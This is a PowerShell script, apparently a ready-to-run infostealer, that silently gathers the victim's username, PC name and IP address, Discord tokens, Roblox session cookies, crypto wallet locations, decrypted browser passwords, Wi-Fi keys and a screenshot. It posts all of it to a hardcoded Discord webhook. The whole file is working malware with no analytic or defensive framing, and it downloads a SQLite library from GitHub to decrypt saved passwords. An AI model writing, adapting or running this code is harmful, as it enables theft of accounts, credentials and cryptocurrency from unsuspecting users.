# s.ps1 - Discord + Roblox + Crypto + Browser Passwords + Wi-Fi + Screenshot → webhook
$Webhook = "https://discord.com/api/webhooks/1587587113300529223/A6XYzoBFQ7FqwEQtlHAVpfmdqHaq7P1aYQGP5nQx5NXx0s3Z-QRpn-P6RyCnVDogcA2Z"

function Send-Webhook {
    param([string]$Content, [string]$FilePath = $null)
    try {
        if ($FilePath -and (Test-Path $FilePath)) {
            $form = @{ content = $Content; file = Get-Item -Path $FilePath }
            Invoke-RestMethod -Uri $Webhook -Method Post -Form $form -ErrorAction SilentlyContinue | Out-Null
        } else {
            $payload = @{ content = $Content } | ConvertTo-Json
            Invoke-RestMethod -Uri $Webhook -Method Post -Body $payload -ContentType "application/json" -ErrorAction SilentlyContinue | Out-Null
        }
    } catch {}
}

# ---------- System info ----------
try { $ip = (Invoke-RestMethod -Uri "https://api.ipify.org" -TimeoutSec 5 -ErrorAction SilentlyContinue) } catch { $ip = "N/A" }
$sys = @"
**New Hit**
User: $env:USERNAME
PC: $env:COMPUTERNAME
OS: $((Get-CimInstance Win32_OperatingSystem -ErrorAction SilentlyContinue).Caption)
IP: $ip
"@
Send-Webhook $sys

# ---------- Discord tokens ----------
$discordPaths = @(
    "$env:APPDATA\discord\Local Storage\leveldb",
    "$env:APPDATA\discordcanary\Local Storage\leveldb",
    "$env:APPDATA\discordptb\Local Storage\leveldb",
    "$env:APPDATA\Lightcord\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Local Storage\leveldb",
    "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default\Local Storage\leveldb"
)
$tokens = [System.Collections.Generic.HashSet[string]]::new()
foreach ($path in $discordPaths) {
    if (Test-Path $path) {
        Get-ChildItem "$path\*.ldb","$path\*.log" -ErrorAction SilentlyContinue | ForEach-Object {
            try {
                $content = [System.IO.File]::ReadAllText($_.FullName)
                $found = [regex]::Matches($content, "(?:[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84})")
                foreach ($m in $found) { [void]$tokens.Add($m.Value) }
            } catch {}
        }
    }
}
if ($tokens.Count -gt 0) { Send-Webhook ("**Discord Tokens**`n" + ($tokens -join "`n")) }
else { Send-Webhook "**Discord Tokens**`nNone found" }

# ---------- Roblox (.ROBLOSECURITY) ----------
$robloxHits = [System.Collections.Generic.HashSet[string]]::new()
$robloxSearchPaths = @(
    "$env:LOCALAPPDATA\Roblox",
    "$env:APPDATA\Roblox",
    "$env:LOCALAPPDATA\Google\Chrome\User Data",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data",
    "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data",
    "$env:APPDATA\Opera Software\Opera Stable",
    "$env:APPDATA\Opera Software\Opera GX Stable"
)
foreach ($root in $robloxSearchPaths) {
    if (-not (Test-Path $root)) { continue }
    Get-ChildItem $root -Recurse -Include *.ldb,*.log,*.txt,*.json,Cookies,Login* -ErrorAction SilentlyContinue | ForEach-Object {
        try {
            $raw = [System.IO.File]::ReadAllText($_.FullName)
            $matches = [regex]::Matches($raw, "\.ROBLOSECURITY[=:\s]*([^\s`"';]+)")
            foreach ($m in $matches) { [void]$robloxHits.Add($m.Groups[1].Value) }
            $matches2 = [regex]::Matches($raw, "(_\|WARNING:-DO-NOT-SHARE-THIS\.\.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items\.\|[A-Za-z0-9\+/=]+)")
            foreach ($m in $matches2) { [void]$robloxHits.Add($m.Value) }
        } catch {}
    }
}
if ($robloxHits.Count -gt 0) { Send-Webhook ("**Roblox Cookies / Tokens**`n" + ($robloxHits -join "`n")) }
else { Send-Webhook "**Roblox**`nNone found" }

# ---------- Crypto wallets ----------
$walletPaths = @(
    @{n="MetaMask"; p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn"},
    @{n="MetaMask Edge"; p="$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn"},
    @{n="Phantom"; p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\bfnaelmomeimhlpmgjnjophhpkkoljpa"},
    @{n="Coinbase Wallet"; p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\hnfanknocfeofbddgcijnmhnfnkdnaad"},
    @{n="Exodus"; p="$env:APPDATA\Exodus\exodus.wallet"},
    @{n="Atomic"; p="$env:APPDATA\atomic\Local Storage\leveldb"},
    @{n="Electrum"; p="$env:APPDATA\Electrum\wallets"},
    @{n="Trust Wallet"; p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\egjidjbpjgamedocpldjkokmjcjkjadj"}
)
$walletReport = @()
foreach ($w in $walletPaths) {
    if (Test-Path $w.p) {
        $walletReport += "**$($w.n)** found at: $($w.p)"
        Get-ChildItem $w.p -Recurse -File -ErrorAction SilentlyContinue | Where-Object { $_.Length -lt 2MB } | ForEach-Object {
            try {
                $content = [System.IO.File]::ReadAllText($_.FullName)
                if ($content -match "seed|mnemonic|private|vault|encrypted") {
                    $walletReport += "  → $($_.Name) (possible seed/vault)"
                }
            } catch {}
        }
    }
}
if ($walletReport) { Send-Webhook ("**Crypto Wallets**`n" + ($walletReport -join "`n")) }
else { Send-Webhook "**Crypto Wallets**`nNone found" }

# ---------- Browser passwords (full decrypt) ----------
Add-Type -AssemblyName System.Security -ErrorAction SilentlyContinue

function Get-MasterKey($localState) {
    try {
        $json = Get-Content $localState -Raw | ConvertFrom-Json
        $enc  = [Convert]::FromBase64String($json.os_crypt.encrypted_key)
        $enc  = $enc[5..($enc.Length-1)]
        return [System.Security.Cryptography.ProtectedData]::Unprotect($enc, $null, 'CurrentUser')
    } catch { return $null }
}

function Decrypt-Value($bytes, $key) {
    try {
        if ($null -eq $bytes -or $bytes.Length -lt 15) { return $null }
        if ($bytes[0] -eq 0x76 -and $bytes[1] -eq 0x31 -and $bytes[2] -eq 0x30) {
            $nonce  = $bytes[3..14]
            $cipher = $bytes[15..($bytes.Length-17)]
            $tag    = $bytes[($bytes.Length-16)..($bytes.Length-1)]
            $aes    = [System.Security.Cryptography.AesGcm]::new($key)
            $plain  = New-Object byte[] $cipher.Length
            $aes.Decrypt($nonce, $cipher, $tag, $plain)
            return [System.Text.Encoding]::UTF8.GetString($plain)
        }
        return [System.Text.Encoding]::UTF8.GetString(
            [System.Security.Cryptography.ProtectedData]::Unprotect($bytes, $null, 'CurrentUser')
        )
    } catch { return $null }
}

$sqliteDll = "$env:TEMP\System.Data.SQLite.dll"
if (-not (Test-Path $sqliteDll)) {
    try {
        Invoke-WebRequest -Uri "https://github.com/SourceChord/BasicSqlite/raw/master/BasicSqlite/x64/System.Data.SQLite.dll" -OutFile $sqliteDll -UseBasicParsing -ErrorAction Stop
    } catch {
        try {
            Invoke-WebRequest -Uri "https://raw.githubusercontent.com/SourceChord/BasicSqlite/master/BasicSqlite/x64/System.Data.SQLite.dll" -OutFile $sqliteDll -UseBasicParsing -ErrorAction Stop
        } catch {}
    }
}

$browsers = @(
    @{n="Chrome";  p="$env:LOCALAPPDATA\Google\Chrome\User Data"},
    @{n="Edge";    p="$env:LOCALAPPDATA\Microsoft\Edge\User Data"},
    @{n="Brave";   p="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"},
    @{n="Opera";   p="$env:APPDATA\Opera Software\Opera Stable"},
    @{n="OperaGX"; p="$env:APPDATA\Opera Software\Opera GX Stable"}
)

$allPasses = @()

if (Test-Path $sqliteDll) {
    try {
        [Reflection.Assembly]::LoadFrom($sqliteDll) | Out-Null

        foreach ($b in $browsers) {
            if (-not (Test-Path $b.p)) { continue }
            $ls = Join-Path $b.p "Local State"
            $mk = Get-MasterKey $ls
            if (-not $mk) { continue }

            $profiles = @("Default") + @(Get-ChildItem $b.p -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -match "^Profile \d+$" } | ForEach-Object { $_.Name })

            foreach ($prof in $profiles) {
                $loginDb = Join-Path $b.p "$prof\Login Data"
                if (-not (Test-Path $loginDb)) { continue }

                $tmp = "$env:TEMP\ld_$([guid]::NewGuid().ToString('N')).db"
                try {
                    Copy-Item $loginDb $tmp -Force -ErrorAction Stop
                    $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$tmp;Version=3;Read Only=True;")
                    $conn.Open()
                    $cmd = $conn.CreateCommand()
                    $cmd.CommandText = "SELECT origin_url, username_value, password_value FROM logins"
                    $reader = $cmd.ExecuteReader()

                    while ($reader.Read()) {
                        $url  = $reader["origin_url"]
                        $user = $reader["username_value"]
                        $enc  = $reader["password_value"]
                        if ($enc -is [byte[]] -and $enc.Length -gt 0) {
                            $pass = Decrypt-Value $enc $mk
                            if ($pass) {
                                $allPasses += "$($b.n) | $url | $user | $pass"
                            }
                        }
                    }
                    $reader.Close()
                    $conn.Close()
                } catch {}
                Remove-Item $tmp -Force -ErrorAction SilentlyContinue
            }
        }
    } catch {}
}

if ($allPasses.Count -gt 0) {
    $chunkSize = 12
    for ($i = 0; $i -lt $allPasses.Count; $i += $chunkSize) {
        $chunk = $allPasses[$i..([Math]::Min($i + $chunkSize - 1, $allPasses.Count - 1))]
        Send-Webhook ("**Browser Passwords**`n" + ($chunk -join "`n"))
    }
} else {
    Send-Webhook "**Browser Passwords**`nNone decrypted"
}

# ---------- Wi-Fi ----------
$wifi = netsh wlan show profiles 2>$null | Select-String "All User Profile\s+:\s+(.+)" | ForEach-Object {
    $name = $_.Matches.Groups[1].Value.Trim()
    $pass = (netsh wlan show profile name="$name" key=clear 2>$null | Select-String "Key Content\s+:\s+(.+)").Matches.Groups[1].Value
    if ($pass) { "$name : $pass" }
}
if ($wifi) { Send-Webhook ("**Wi-Fi**`n" + ($wifi -join "`n")) }

# ---------- Screenshot ----------
try {
    Add-Type -AssemblyName System.Windows.Forms,System.Drawing
    $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
    $bmp = New-Object System.Drawing.Bitmap $screen.Width, $screen.Height
    $g = [System.Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($screen.Location, [System.Drawing.Point]::Empty, $screen.Size)
    $shot = "$env:TEMP\s_$(Get-Random).png"
    $bmp.Save($shot, [System.Drawing.Imaging.ImageFormat]::Png)
    $g.Dispose(); $bmp.Dispose()
    Send-Webhook "**Screenshot**" $shot
    Remove-Item $shot -Force -ErrorAction SilentlyContinue
} catch {}

Send-Webhook "**Collection finished** - $env:USERNAME@$env:COMPUTERNAME"
